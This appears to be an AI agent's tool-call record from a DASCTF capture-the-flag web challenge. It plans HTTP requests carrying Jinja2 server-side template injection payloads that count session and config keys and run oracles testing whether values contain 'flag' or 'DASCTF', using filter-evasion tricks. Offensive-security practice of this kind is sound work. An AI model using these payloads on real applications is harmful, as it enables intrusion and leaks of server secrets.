# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"count_session_config_keys","next_movements":[{"content":"计数session键数确认是否有隐藏键","id":"count_session_keys","op":"add"},{"content":"计数config键数验证是否28个标准键","id":"count_config_keys","op":"add"},{"content":"oracle检测session值是否含flag","id":"session_flag_value_oracle","op":"add"},{"content":"oracle检测config值是否含DASCTF/flag/路径","id":"config_flag_pattern_oracle","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"session_key_count\",\"tool_name\":\"do_http_request\",\"call_intent\":\"principal={%for k in session%}{%print(1)%}{%endfor%} 计数session键数(每个key输出1,拼接后数字位数=键数)\",\"depends_on\":[]},{\"call_id\":\"config_key_count\",\"tool_name\":\"do_http_request\",\"call_intent\":\"principal={%for k in config%}{%print(1)%}{%endfor%} 计数config键数验证是否28个\",\"depends_on\":[]},{\"call_id\":\"session_flag_oracle\",\"tool_name\":\"do_http_request\",\"call_intent\":\"principal={%for k in session%}{%if 'flag' in ('%(' ~ k ~ ')s' % session)%}{%print(1)%}{%endif%}{%endfor%}{%print(7*7)%} 检查session所有值是否含flag子串\",\"depends_on\":[]},{\"call_id\":\"config_dasctf_oracle\",\"tool_name\":\"do_http_request\",\"call_intent\":\"principal={%set u='%c'%95%}{%for k in config%}{%if ('DA' ~ 'SCTF') in ('%(' ~ k ~ ')s' % config)%}{%print(1)%}{%endif%}{%endfor%}{%print(7*7)%} 检查config值是否含DASCTF模式\",\"depends_on\":[]}]"}
```

